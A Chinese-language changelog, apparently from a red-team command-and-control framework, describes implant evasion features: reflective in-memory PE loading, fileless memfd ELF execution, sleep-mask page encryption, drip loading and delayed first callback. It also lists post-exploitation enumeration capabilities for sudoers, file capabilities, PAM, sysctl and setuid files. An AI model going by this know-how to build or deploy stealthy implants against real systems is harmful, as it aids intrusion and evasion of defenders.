  - **Windows 原生 Ghost 链去临时 EXE**（`implant/ghost/stage1/stage1.c`、`stage0/stage0.c`、`common/ghost_abi.h`）：Stage-1 重写为纯内存反射 PE64 加载器——解密核心后依次校验 PE32+ 头/节边界、以 Drip Loading 分片拷贝头与节、应用 DIR64/HIGHLOW 重定位、解析导入表（`LoadLibraryA`/`GetProcAddress`，支持按序号/名称导入并挂接 `CreateThread` IAT）、初始化静态 TLS（扩展 TEB TLS 指针数组并把核心 `_tls_index` 固定为 1024；每个经 hook 创建的线程分配独立 TLS 块并在返回/异常退出前恢复原始 TEB TLS 指针，避免 loader 线程退出堆损坏；调用进程/线程 TLS 回调）、最优努力注册 `RtlAddFunctionTable`、按节设置 W^X 权限、头部只读、`FlushInstructionCache`，随后在 Stage-0 进程内直接调用核心入口；不再写 `%TEMP%` 临时 EXE。Stage-0 API 表新增 `VirtualProtect`/`FlushInstructionCache`/`LoadLibraryA`/`GetProcAddress`/`CreateThread`/`GetCurrentProcess`/`VirtualQuery`；失败/篡改仍静默退出并清零明文与密钥。
  - **Linux 纯内存 ELF 加载（memfd）**（`implant/ghost/loader-linux/`、`internal/ghostbuild.BuildLinux`）：新增 Go ELF Stage-0 loader（`GOOS=linux GOARCH=amd64 CGO_ENABLED=0`），读取自身 `/proc/self/exe` 附加包（`CSGHOST1` header flags=1 + AES-256-GCM 密封核心 ELF + `CSGHOSTF` footer），按环境绑定变量（`-X main.envBindName`）或嵌入随机 lab 主密钥（`-X main.embeddedMasterKeyHex`）派生 K2 解密校验 ELF，按 Drip 分片写入 `memfd_create` 匿名内存对象（片间按 `drip_delay_ms` 等待），通过 `/proc/self/fd/N` 执行（内核 ELF 加载），全程不写磁盘临时文件；绑定不匹配/篡改/非 ELF 静默退出。`c2ctl build --ghost-native --goos linux --goarch amd64` 自动选择 `BuildLinux`；`rustbuild.ValidateTarget` 允许 Windows/Linux amd64。
  - 同步修复：`implant/workhorse-rs/src/capability/dns.rs` 的 `parse_hosts_file` 之前仅在 `cfg(any(target_os="linux", test))` 编译导致 Windows release 构建失败，现改为所有平台编译（Windows hosts 文件枚举路径可用）。
  - 测试与验证：Go `internal/ghostbuild` `TestGhostNativeChainBuildAndRun` 更新测试核心为 `__thread` + `CreateThread` 并断言 `tls=77 thread=77` 与无 `csg*` 临时文件（Windows PASS 5.09s）；新增 `TestGhostLinuxMemfdBuildAndRun`（WSL PASS 2.40s：ELF 包装/不泄漏明文/环境绑定缺失与错误静默/正确绑定运行核心/无临时文件/篡改拒绝/参数校验）；`internal/rustbuild` 增补 Linux ghost-native 校验测试；Go `internal/ghostbuild`/`internal/rustbuild`/`cmd/c2ctl`（Windows/WSL）通过、`go build ./...`、`go vet`；Rust Windows 81 正常/75 ghost、Linux 74/69；opt-in `TestRustWorkhorseDefaultBuildSmoke` 在 Windows PASS 210.75s（含 `--ghost-native` 真实 Rust 核心上线并 COMMITTED `linux.whoami`）、WSL Linux PASS 141.28s（含 Linux `--ghost-native` memfd 真实 Rust 核心上线并 COMMITTED `linux.whoami`）。
  - 边界：Windows Stage-1 反射加载覆盖 x64 PE32+、重定位、导入、TLS/回调、`RtlAddFunctionTable`、W^X 与入口调用，但不是完整 OS loader：不处理 delay-load import/CFG/CET 注册/APC 注入线程/TLS 以外的 loader 通知，核心映像常驻至进程退出；`CreateThread` hook 仅覆盖经该导入创建的线程，非经此入口创建的线程无核心 TLS；`current_exe()` 仍指向 Stage-0 包装器（BOF 隔离子进程通过重新执行包装器工作，未在 ghost-native 下单独实机验证）。Linux 当时采用无文件 `memfd_create` + `/proc/self/fd/N` ELF 执行（已由第二十二批升级为 sealed memfd + `dlopen` 同进程调用 `ghost_entry`，可选深睡核心 `.text` 自加密；`current_exe()` 保持包装器路径）；loader 为 Go ELF（第二十二批起需要 cgo/gcc）；Windows 端仍需 mingw-w64 gcc，Linux 端需 Go 工具链；`--ghost-bind-env` 值仍只参与构建期密钥派生。
- **P1/M13 隐蔽基线第三批：SleepMask 代码页/堆保护与安全点门控（2027-01-02）**：
  - **安全点门控与三档自适应休眠**（`implant/workhorse-rs/src/safepoint.rs`）：`SleepTier` 分 `L1_active`/`L2_light`/`L3_deep`；`classify` 判定规则为 0 时长→Active，存在活跃任务/流/worker→Light，休眠 `<5s`→Light，否则 Deep。`WorkerGuard` 通过 `TaskRuntime::spawn` 包裹每个能力任务；`begin_sleep`/`begin_sleep_with` 仅在 Deep 候选时置 `SLEEP_PENDING` 并在 50ms 预算内轮询 `active_workers()==0`，超时或已有 deep 活动则降级 Light（reason `safepoint timeout`/`deep sleep already active`）；Deep 许可 `SleepPermit` 以 RAII 持有 `DEEP_ACTIVE` 并在 Drop 清零。主循环 idle sleep 取得许可后才会在 Deep 档执行深层保护；L1/L2 仅保留原有密钥/结果 ring 密封，避免高频 `mprotect`/`VirtualProtect` 风暴。
  - **堆保护**（`implant/workhorse-rs/src/memcloak.rs` `SecretPage` + `sleepmask.rs`）：睡眠密封状态从普通 `Vec` 迁入页对齐隔离页 `SecretPage`（Unix `mmap`+`mlock`、Linux `MADV_DONTDUMP` / Windows `VirtualAlloc`+`VirtualLock`，均尽力而为），在 `memledger` 以 `Secret/DeepEncrypt/ReadWrite` 注册；`cloak_no_access` 切 `PROT_NONE`/`PAGE_NOACCESS`，`uncloak_rw` 恢复读写；`Drop` 在恢复访问后零化整页、释放并注销账本。`SleepGuard::cloak_for_deep_sleep` 同时保护 secret page 与代码页；`rotate` 在深层遮蔽中仅临时恢复 secret page 完成密钥轮换并重新遮蔽；`restore`/`Drop` 自动先解除深层遮蔽。
  - **代码页遮蔽引擎**（`memcloak.rs` `CodeCloak`）：为注册的 `CodeModule/DeepEncrypt` 且 `parked=true`、保护权限统一（`Mixed` 跳过）的区段生成随机 32 字节临时密钥（`ProtectedKey`），逐区切 RW、以 XChaCha20-Poly1305 原地加密（随机 24 字节 nonce、tag 存放在区段外、AAD `cyberstrike/workhorse/sleepmask/code/v1`）、按登记的原保护恢复（RX/RW 等），失败自动回滚已处理区段；`restore_all` 逆序解密并恢复权限，`Drop` 兜底解密。当前 BOF/BOF-PE/COFF 仍登记为 `Mixed`/`parked=false`（活跃任务期间绝不遮蔽），因此生产路径在无停靠代码区时为空操作，单元测试用停靠测试页验证加密/恢复。
  - 测试与验证：Rust 新增 `sleepmask_deep_cloak_safepoint_and_memcloak`（三档分类、WorkerGuard、50ms 超时降级、SecretPage 遮蔽/恢复与账本注销、CodeCloak 加密/恢复并跳过活跃与 Mixed 区段、SleepGuard 深层遮蔽+旋转中轮换+恢复），现有 `sleepmask_seals_restores_rotates_client_and_ring` 改用 `tamper_sealed`；Windows Rust 81 正常/75 ghost、Linux Rust 74/69；Linux e2e `TestM10CheckinDelayConfig` PASS 64.16s、`TestM8ConcurrentTasksKeepBeaconResponsive` PASS 4.27s（共 68.445s，实机验证 SecretPage 休眠/恢复与 WorkerGuard 任务并发）。
  - 边界：主二进制自身 `.text` 全代码页加密未启用（Rust 仍为多线程 tokio 运行时，需单线程反应堆+带外注入桩/ROP 链才能安全翻页；当前安全点门控在并发/短休眠时保守降级 L2）；代码页遮蔽引擎当前仅作用于显式 `parked=true` 的统一保护区段，尚无生产停靠代码模块缓存；`SecretPage` 保护为本进程用户态页保护（非内核态 EDR 不可读）；不改变协议/网络与治理策略边界。
- **P1/M13 隐蔽基线第二批：Drip Loading 与细粒度内存账本（2027-01-02）**：
  - 新增 `drip_delay_ms` 配置（毫秒，0 关闭，最大 1000；不新增 proto）：`provision.ImplantConfig`/`MaxDripDelayMs` 校验与往返；Rust `ImplantConfig.drip_delay_ms` 校验，`main()` 在启动时配置全局 `drip` 延迟；BOF 隔离子进程通过 `HelperRequest.drip_delay_ms` 继承延迟。`drip.rs` 提供 `copy_with_drip`/`copy_with_global_drip`/`maybe_pause`：按 64 KiB 分片拷贝并在片间 `sleep(drip_delay_ms)`（0 时单次拷贝/无暂停）。
  - **Drip Loading 落点**：① 原生 Ghost 链：`ghost_abi.h` 的 `ghost_stage1_api_t` 增加 `Sleep` 指针，Stage-0 填充 `api.Sleep = Sleep`；`ghostbuild.Options.DripDelayMs` 校验 ≤1000 并向 Stage-1 编译注入 `-DCS_GHOST_DRIP_DELAY_MS` / `-DCS_GHOST_DRIP_CHUNK_BYTES=65536u`，Stage-1 `cs_write_all` 将解密核心写临时文件拆为 64 KiB 分片、片间调用 `api->Sleep(delay)`（延迟 0 时不调用），`Result.DripDelayMs` 回传；`c2ctl build --ghost-native --drip-delay-ms` 同时用于嵌入配置与 `ghostbuild.Options`。② Rust Workhorse 动态加载：`linux.bof_pe`（PE 头/节拷贝 + 每页保护翻转间）与 `linux.bof`（COFF 节拷贝 + 每段保护翻转间，Windows VirtualAlloc / Unix mmap 两路径）使用全局 drip 延迟分片拷贝与操作间暂停；默认 0 保持原路径。
  - **细粒度内存账本**（`implant/workhorse-rs/src/memledger.rs`）：全局线程安全区段账本，记录 `id/base/size/tier(Secret/CodeModule/TransientIo)/policy(DeepEncrypt/ZeroizeOnly/Exempt)/tag`，提供 `register_region`/`unregister_region`/`snapshot`/`find_containing`/`stats`。BOF-PE 与 COFF 在分配后立即以 `CodeModule`/`DeepEncrypt`（tag `bof_pe`/`coff_bof`）登记，拷贝/重定位/导入解析/保护任一失败路径先注销并释放；`Module::close` 在清零并释放/解除映射后注销，`Drop` 兜底调用 close；测试可快照核对无残留。
  - 构建与操作入口：`c2ctl build`/`implant enroll` 新增 `--drip-delay-ms`；BuildFactory `Spec.DripDelayMs`（YAML/JSON `drip_delay_ms`，`ParseSpec` ≤1000，写入嵌入配置与 lineage）；Web `/api/web/build`、`/api/web/preflight` 接收并校验（`validateDripDelayMs`，越界 400，响应回显），`PayloadsView` 新增「分滴加载延迟（毫秒）」输入并重建 `web/dist`；0 时行为与旧版完全一致。
  - 测试与验证：Go `internal/provision` `TestDripDelayConfigRoundTripAndBounds`、`internal/buildfactory` spec 测试、`internal/ghostbuild` `TestDripDelayValidationAndStage1Flags` + 原生链构建/运行（`DripDelayMs=1`，Windows 实跑 PASS 5.06s）、`internal/server` `TestValidateDripDelayMs`/preflight 越界；Rust `config_drip_delay_default_and_bounds`、`drip_chunked_copy_and_memory_ledger`；Windows Rust 80 正常/74 ghost、Linux Rust 73/68；Go `provision/buildfactory/ghostbuild/c2ctl/server`（Windows/WSL）通过；`go build ./...`、`go vet`；Linux e2e `TestM10CheckinDelayConfig` 同时断言 `--drip-delay-ms 25` 写入配置并保持上线/whoami，PASS 62.27s。
  - 边界：延迟为固定毫秒、分片固定 64 KiB；仅作用于 Stage-1 临时核心落盘与 Workhorse BOF/BOF-PE/COFF 内存加载/保护翻转，不覆盖内核加载器或原生 Ghost Stage-0/Stage-1 区段移交账本；内存账本目前登记动态模块区段，尚未接入代码页/堆加密与 native Ghost 多区段移交；`drip_delay_ms` 增加延迟与耗时（最大 1000ms/片），默认 0；不改变 Noise/协议/治理与策略边界。
- **P1/M13 隐蔽基线第一批：首次回连延迟 `checkin_delay`（2027-01-01）**：
  - 新增隐式启动静默期配置 `checkin_delay_sec`（秒，0 关闭，最大 3600；不新增 proto 字段，仅配置 JSON/build spec/Web 请求）：`provision.ImplantConfig`（`MaxCheckinDelaySec` 校验、`MarshalConfig`/`ParseConfig` 往返）、Rust Workhorse `ImplantConfig.checkin_delay()` 校验与 `main()` 在 kill-date 检查之后、首次 `Client::new`/握手之前执行 `tokio::time::sleep`（`--self-test` 提前返回不受影响；仅在进程启动时等待一次，不改变重连退避/心跳/轮询节奏）。用于拉开“进程加载完成”与“首次 C2 外联”的时间关联，不引入任何新网络行为。
  - 构建与操作入口：`c2ctl build --checkin-delay-sec N`、`c2ctl implant enroll --checkin-delay-sec N`；BuildFactory `Spec.CheckinDelaySec`（YAML/JSON `checkin_delay_sec`，`ParseSpec` 校验 ≤3600，写入嵌入配置与 payload lineage）；Web `/api/web/build` 与 `/api/web/preflight` 接收并校验 `checkin_delay_sec`，`PayloadsView` 新增「首次回连延迟（秒）」输入并重建 `web/dist`。未设置或 0 时行为与之前完全一致。
  - 测试：`internal/provision/config_test.go` `TestCheckinDelayConfigRoundTripAndBounds`、`internal/buildfactory/factory_test.go`（`checkin_delay_sec` 解析与越界拒绝）、`internal/server/webbuild_test.go` `TestValidateCheckinDelaySec`、`internal/server/webpreflight_test.go`（越界 400 且不触发 cargo/构建）、Rust `tests.rs::config_checkin_delay_default_and_bounds`（缺省 0、12 秒、3600 上限与 3601 拒绝）、Linux e2e `TestM10CheckinDelayConfig`（enroll 写入延迟 2 秒；700ms 时无 ONLINE 会话、首次上线耗时 ≥1.7s、随后 `linux.whoami` COMMITTED）。
  - 验证：Go `go test ./internal/provision ./internal/buildfactory ./cmd/c2ctl ./internal/server -count=1`（Windows/WSL）通过；Windows Rust 78 正常/72 ghost、Linux Rust 71/66；`go build ./...`、`go vet`；Linux e2e `TestM10CheckinDelayConfig` PASS 64.12s。边界：延迟为固定整数秒、不加抖动；只在首次握手前等待一次（重连/重密钥不等待）；不改变退避、睡眠、心跳与网络协议；仅缓解加载-首次回联时序关联，不替代内存/传输层隐蔽能力。
- **P1/M13 后渗透能力包 v3-2 第二十批：sudoers 配置枚举（2027-01-02）**：
  - 新增内置能力 `linux.sudoers_enum`（总数 63；别名 `sudoers_enum`/`sudoers-enum`/`sudoers`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.sudoers_enum.v1`、OS linux、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64），未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, entries:[{source, kind, subject, host, runas, options, command, raw}]}`。
  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/sudoers.rs`）：Linux 只读解析 `/etc/sudoers`（source `sudoers`）与 `/etc/sudoers.d/*`（source `sudoers_d`；跳过隐藏文件、含 `.` 或 `~` 结尾文件以匹配 sudo 行为，按文件名排序，最多 64 个普通文件且单文件 ≤256 KiB）；支持最多 16 行反斜杠续行，`#include`/`#includedir`/`@include`/`@includedir` 记为 `kind=include`（subject 为目标路径），引号外 `#` 注释剥离但保留行首 `#<uid>` 用户规格；`Defaults` 行记为 `kind=default`（subject 为 `:user`/`@host`/`!cmd` 绑定或空，options 为其余参数），`User_Alias`/`Host_Alias`/`Runas_Alias`/`Cmnd_Alias` 记为 `kind=alias`，普通规则记为 `kind=rule` 并解析 `subject host=(runas) [tags] command`（识别 `NOPASSWD:`/`PASSWD:`/`NOEXEC:`/`EXEC:`/`SETENV:`/`NOSETENV:`/`LOG_INPUT:`/`NOLOG_INPUT:`/`LOG_OUTPUT:`/`NOLOG_OUTPUT:`/`MAIL:`/`NOMAIL:`/`FOLLOW:`/`NOFOLLOW:`/`INTERCEPT:`/`NOINTERCEPT:` 及相邻标签）；无法解析的行跳过；字段截断、去重、按 `(source,kind,subject,host,runas,options,command,raw)` 排序并按 `max_items` 截断（`truncated`）；非 Linux 返回 `{supported:false, os, note}`。
  - 报告 ATT&CK 映射 `linux.sudoers_enum` → `T1083`（File and Directory Discovery）；无新增世界模型投影（只读本地 sudoers 配置枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestSudoersEnumBuiltin`、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::sudoers_enum_parsers_and_capability`（Defaults/别名/规则/标签/续行/include/注释与 `#uid` 解析、排序截断去重、非法参数与能力调用；非 Linux 断言 supported=false）、Linux e2e `tests/e2e/m10_sudoers_enum_test.go` `TestM10SudoersEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、字段与可读 sudoers 来源校验）。验证：Windows Rust 84 正常/78 ghost、Linux Rust 76/71、Go capability/task/report 测试与 `go vet`/`go build` 通过；Linux e2e PASS 67.80s。
  - 边界：只读解析配置文本，不展开 include/别名、不执行 `sudo`/`visudo`、不校验 sudoers 语义；仅 `/etc/sudoers` 与 `/etc/sudoers.d/*`（不扫描其他路径）；`sudoers.d` 中按 sudo 约定跳过含 `.` 或 `~` 文件；续行最多 16 行；标签集为有限列表，复杂/未知语法保留在 command/raw 或跳过；普通权限通常无法读取 0440 的 `/etc/sudoers`，不可读文件静默跳过；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第十九批：文件 capability 枚举（2027-01-02）**：
  - 新增内置能力 `linux.file_cap_enum`（总数 62；别名 `file_cap_enum`/`file-cap-enum`/`filecaps`/`getcap`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.file_cap_enum.v1`、OS linux、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64），未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, entries:[{path, source, capabilities, inheritable, effective, root_id, raw}]}`。
  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/file_cap.rs`）：Linux 只读扫描 `/usr/bin`、`/usr/sbin`、`/bin`、`/sbin`、`/usr/local/bin`、`/usr/local/sbin`（source `usr_bin`/`usr_sbin`/`bin`/`sbin`/`usr_local_bin`/`usr_local_sbin`，目录 canonicalize 去重、每目录最多 4096 项），仅 `symlink_metadata` 普通文件；通过 `libc::getxattr` 读取 `security.capability` 扩展属性并解析 `vfs_cap_data` 修订 1/2/3（12/20/24 字节，32/64 位 capability 位图、effective 标志、rev3 rootid，未知 revision/flag 跳过）；将 0..40 位 capability 位映射为规范名称（`cap_chown`…`cap_checkpoint_restore`，未知高位输出 `cap_<n>`），permitted 写入 `capabilities`、inheritable 写入 `inheritable`、原始 xattr 十六进制写入 `raw`；`sources` 仅记录实际命中目录；非 Linux 返回 `{supported:false, os, note}`。字段截断、去重、按 `(source,path,capabilities,inheritable,effective,root_id,raw)` 排序并按 `max_items` 截断（`truncated`）。
  - 报告 ATT&CK 映射 `linux.file_cap_enum` → `T1083`（File and Directory Discovery）；无新增世界模型投影（只读本地文件 capability 元数据枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestFileCapEnumBuiltin`、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::file_cap_enum_parsers_and_capability`（rev1/2/3 xattr 解析、64 位位映射、未知位与畸形输入拒绝、排序截断去重、非法参数与能力调用；非 Linux 断言 supported=false）、Linux e2e `tests/e2e/m10_file_cap_enum_test.go` `TestM10FileCapEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、字段与命中源目录校验）。验证：Windows Rust 83 正常/77 ghost、Linux Rust 75/70、Go capability/task/report 测试与 `go vet`/`go build` 通过；Linux e2e PASS 66.61s。
  - 边界：只读 `getxattr` 元数据，不执行/读取/修改目标文件，不调用 `getcap`/`setcap`，不扫描任意目录（仅六个固定标准目录顶层、不递归、不跟随符号链接）；仅 `security.capability` xattr（不含 ACL/SELinux label/文件内容哈希）；不支持 xattr 的文件系统/不可读路径静默跳过；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第十八批：容器环境指示枚举（2027-01-01）**：
  - 新增内置能力 `linux.container_enum`（总数 60；别名 `container_enum`/`container-enum`/`container`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.container_enum.v1`、OS linux、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64，作用于 indicators 截断）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, containerized, sources, count, truncated, indicators:[{source, path, detail}], sockets:[{runtime, path, exists}]}`。
  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/container.rs`）：Linux 只读检查 `/proc/self/cgroup` 中的运行时标记（`docker`/`kubepods`/`kubernetes`/`containerd`/`libpod`/`podman`/`crio`，source `proc_cgroup`）、标记文件 `/.dockerenv`（`dockerenv`/docker）与 `/run/.containerenv`（`containerenv`/podman）、`/run/systemd/container` 内容规范化（`systemd_container`），并探测常见运行时 Unix 套接字存在性（`containerd` `/run/containerd/containerd.sock`、`crio` `/var/run/crio/crio.sock`、`docker` `/var/run/docker.sock`、`podman` `/run/podman/podman.sock`，`exists` 为布尔值）；`containerized` 由 indicators 非空推导，`sources` 仅记录实际产生指示的来源。非 Linux 目标返回 `{supported:false, os, note}`。指示按 `(source,path,detail)` 去重排序并按 `max_items` 截断（`truncated`），套接字按 `(runtime,path,exists)` 去重排序。
  - 报告 ATT&CK 映射 `linux.container_enum` → `T1613`（Container and Resource Discovery）；无新增世界模型投影（只读本地容器环境指示枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestContainerEnumBuiltin`、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::container_enum_parsers_and_capability`（cgroup 标记解析、运行时名称规范化、排序截断去重、空指示 containerized=false、非法参数与能力调用；非 Linux 断言 supported=false）、Linux e2e `TestM10ContainerEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、字段与标记文件来源校验）。
  - 边界：只读，不连接/调用容器运行时套接字（仅 `symlink_metadata` 检查路径存在性），不访问 Docker/Podman/Kubernetes API，不枚举容器/镜像/卷清单；cgroup 检测为启发式字符串匹配，namespaced/隐藏运行时或重命名套接字可能漏报；仅 Linux；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第十七批：内核编译配置枚举（2027-01-01）**：
  - 新增内置能力 `linux.kernel_config_enum`（总数 59；别名 `kernel_config_enum`/`kernel-config-enum`/`kconfig`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.kernel_config_enum.v1`、OS linux、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, entries:[{key, value, source}]}`。
  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/kernel_config.rs`）：Linux 只读优先读取并解压 `/proc/config.gz`（压缩上限 1 MiB、解压上限 4 MiB，source `proc_config_gz`）；不可用时回退 `boot_config_candidates`：先尝试 `/boot/config-<uname release>`，再按名称排序扫描 `/boot/config*`（普通文件 ≤4 MiB，source `boot_config`，取首个解析出条目的文件）。解析 `CONFIG_*` 行（`CONFIG_X=y|m|整数|字符串` 保留原值；`# CONFIG_X is not set` 归一化为值 `n`；忽略其他注释/非 CONFIG 行/空值），字段截断（key 128、value 512）、去重、按 `(source,key,value)` 排序并按 `max_items` 截断（`truncated`）；`sources` 仅记录实际产生条目的来源。非 Linux 目标返回 `{supported:false, os, note}`。
  - 报告 ATT&CK 映射 `linux.kernel_config_enum` → `T1082`（System Information Discovery）；无新增世界模型投影（只读本地内核配置文件枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestKernelConfigEnumBuiltin`、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::kernel_config_enum_parsers_and_capability`（内核配置行解析、gzip 解压解析、非法 gzip 返回空、排序截断去重、非法参数与能力调用；非 Linux 断言 supported=false）、Linux e2e `TestM10KernelConfigEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、字段与 `proc_config_gz` 来源校验）。
  - 边界：只读，不修改内核或启动配置；仅 `/proc/config.gz` 与 `/boot/config*`（不支持压缩的 `/boot` 文件、`/usr/src` 或其他路径）；`/proc/config.gz` 不可用且 `/boot` 无配置时返回空 `entries`；gzip 解压失败/超限返回空并回退；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第十六批：PAM 认证配置枚举（2027-01-01）**：
  - 新增内置能力 `linux.pam_enum`（总数 58；别名 `pam_enum`/`pam-enum`/`pam`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.pam_enum.v1`、OS linux、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, rules:[{service, type, control, module, args, source}]}`。
  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/pam.rs`）：Linux 只读解析 `/etc/pam.d/*`（最多 128 个文件、单文件 ≤256 KiB、跳过隐藏文件，source `pam_d`，`service` 取文件名）与 `/etc/pam.conf`（旧式 `service type control module [args]` 格式，source `pam_conf`）；单行规则解析 `auth`/`account`/`password`/`session` 四种类型（剥离旧式 `-` 前缀并小写化）、支持方括号复合 control（如 `[success=1 default=ignore]`）、module 与剩余 args，忽略空行与 `#` 注释，跳过 `@include` 等非标准行；`sources` 仅记录实际产生规则的来源。非 Linux 目标返回 `{supported:false, os, note}`。字段截断（service 128、type 16、control 128、module/args 512）、去重、按 `(source,service,type,control,module,args)` 排序并按 `max_items` 截断（`truncated`）。
  - 报告 ATT&CK 映射 `linux.pam_enum` → `T1082`（System Information Discovery）；无新增世界模型投影（只读本地认证配置枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestPamEnumBuiltin`、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::pam_enum_parsers_and_capability`（pam.d/pam.conf 解析、复合 control、排序截断去重、非法参数与能力调用；非 Linux 断言 supported=false）、Linux e2e `TestM10PamEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、字段与 `pam_d` 来源校验）。
  - 边界：只读，不修改/测试 PAM 配置；不解析 `@include`、`include`/`substack` 引用的其他文件，不展开括号 control 语义，不含 `/etc/security/*` 附加模块配置；PAM 文件受权限限制（不可读文件跳过）；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第十五批：内核 sysctl 参数枚举（2027-01-01）**：
  - 新增内置能力 `linux.sysctl_enum`（总数 57；别名 `sysctl_enum`/`sysctl-enum`/`sysctl`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.sysctl_enum.v1`、OS linux、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, entries:[{key, value, source}]}`。
  - 仅实现 Rust Workhorse（`implant/workhorse-rs/src/capability/sysctl.rs`）：Linux 只读递归扫描 `/proc/sys`（目录深度 ≤6、每目录最多 4096 项、文件 ≤4 KiB、全局最多 8192 项，路径 `/`→`.`、键名小写，source `proc_sys`），并解析 `/etc/sysctl.conf`（source `sysctl_conf`）与 `/etc/sysctl.d/*.conf`（最多 64 个文件，source `sysctl_d`；支持 `key = value`/`key=value`、忽略空行与 `#`/`;` 注释、剥离 `-` 忽略错误前缀、键中 `/`→`.` 与小写化）；`sources` 仅记录实际产生条目的来源。非 Linux 目标返回 `{supported:false, os, note}`。字段截断（key 256、value 512）、去重、按 `(source,key,value)` 排序并按 `max_items` 截断（`truncated`）。
  - 报告 ATT&CK 映射 `linux.sysctl_enum` → `T1082`（System Information Discovery）；无新增世界模型投影（只读本地内核参数与配置文件枚举）。
  - 测试：`internal/capability/builtin_test.go` `TestSysctlEnumBuiltin`、`internal/task/caps_v3_governance_test.go`（低噪声人工直接 `QUEUED`）、Rust `tests.rs::sysctl_enum_parsers_and_capability`（sysctl.conf 解析、临时 proc_sys 目录递归扫描、排序截断去重、非法参数与能力调用；Linux 断言 sources 含 `proc_sys`，非 Linux 断言 supported=false）、Linux e2e `TestM10SysctlEnumCapability`（非法参数拒绝、低噪声无审批 COMMITTED、字段与 `proc_sys` 来源校验）。
  - 边界：只读，不写入/修改任何 sysctl；`/proc/sys` 受目标进程权限与命名空间限制，不可读项跳过；配置文件仅单行 `key=value` 语法（不支持多行值、不解析 drop-in 覆盖优先级，仅按来源分别列出）；仅 `/etc/sysctl.conf` 与 `/etc/sysctl.d/*.conf`（不含 `/run`、`/usr/lib`）；只读无 footprint；`max_items` 默认 64 以尽量保持内联，超出服务端 16 KiB 内联阈值时转存 Artifact。
- **P1/M13 后渗透能力包 v3-2 第十四批：setuid/setgid 文件枚举（2027-01-01）**：
  - 新增内置能力 `linux.suid_enum`（总数 56；别名 `suid_enum`/`suid-enum`/`suid`；`NoiseTier=1`、`AT_LEAST_ONCE`、`AIAllowed=true`、`SHARED_READ`、`TaintOutput=true`、`OutputNormalizer=norm.linux.suid_enum.v1`、OS linux、默认任务超时 20s）；参数仅 `max_items`（1..512，默认 64）；未知参数拒绝。结果为 `google.protobuf.Struct`：`{supported, os, sources, count, truncated, entries:[{path, source, setuid, setgid, owner, group, uid, gid, mode, size_bytes}]}`。
